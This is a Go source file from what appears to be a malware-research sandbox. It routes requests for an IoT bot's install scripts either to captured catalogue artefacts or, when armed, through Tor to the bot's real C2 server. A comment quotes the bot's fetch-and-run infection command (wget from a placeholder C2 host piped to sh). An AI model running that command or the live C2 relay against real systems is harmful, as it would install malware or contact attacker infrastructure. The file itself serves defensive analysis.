// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package puits

import (
	"net/http"
	"net/netip"
	"strings"
)

// SBX Vivarium, V1b (#4663) — servir iothunt INERTEMENT pour qu'il VIVE dans le clone. Le robot iothunt s'installe par
// « wget http://<C2>:8081/agent/install?token=… ; sh ». Deux chemins, selon l'armement :
//
//   - path 1 (défaut, SANS armement) : le puits sert lui-même /agent/install et /agent/agent.sh depuis le CATALOGUE du
//     passage (artefacts DÉJÀ capturés, jamais un binaire neuf), INERTEMENT. C'est la remise de catalogue déjà en
//     place (#4574/#4657, verdict « catalogue ») : elle sert même avec une query string (le nom final suffit), donc
//     l'agent s'installe → ses checkin/poll tombent sur l'adaptateur iothunt → OK 60/vide → robot observé. Le geste
//     `c2-iothunt-servir ID` ne fait que DÉPOSER les artefacts capturés dans passages/<id>/catalogue/ ; rien à armer
//     côté puits. Aucune sortie réelle ; catalogue vide = 404 (comportement #4661/#4574 inchangé).
//
//   - path 2 (mode vivant ARMÉ, DEST en liste blanche) : la requête est RELAYÉE vers le vrai C2 PAR TOR seulement
//     (c2_iothunt_tor.go), query string CONSERVÉE (protocole du C2) ; c'est là qu'on récupère l'install réel et ses
//     évolutions, captés dans c2/modules/<sha>, jamais exécutés. Tor absent/refus : connexion coupée, jamais en clair.
//
// Ce fichier ne porte que le path 2 et l'aiguillage ; le path 1 reste la remise générique du catalogue du gestionnaire.
// Le refus des query strings du relais NOMMÉ de session (#4657, anti-exfiltration en clair) reste INTACT : path 2 est
// distinct (Tor-only, borné, C2 explicitement armé).

var iothuntArtefacts = map[string]bool{"/agent/install": true, "/agent/agent.sh": true}

// servirIothunt : vrai si la requête (artefact iothunt) a été RELAYÉE par Tor (path 2, réponse écrite ou connexion
// coupée). Faux dans tous les autres cas => le gestionnaire reprend son flux normal, dont la remise de catalogue
// (path 1) qui sert l'artefact capturé s'il est présent, sinon 404.
func (p *Puits) servirIothunt(w http.ResponseWriter, r *http.Request, id, schema, dest string, port int,
	orig netip.AddrPort, origOk bool) bool {
	if !iothuntArtefacts[r.URL.Path] || id == HorsPassage || !origOk || !p.adaptateursActifs() {
		return false
	}
	reg := p.reglageC2()
	destNu, _, _ := strings.Cut(dest, "?") // jamais la query (jeton en clair) dans ce qu'on journalise
	return p.relayerIothuntVivant(w, r, id, reg, schema, destNu, orig)
}
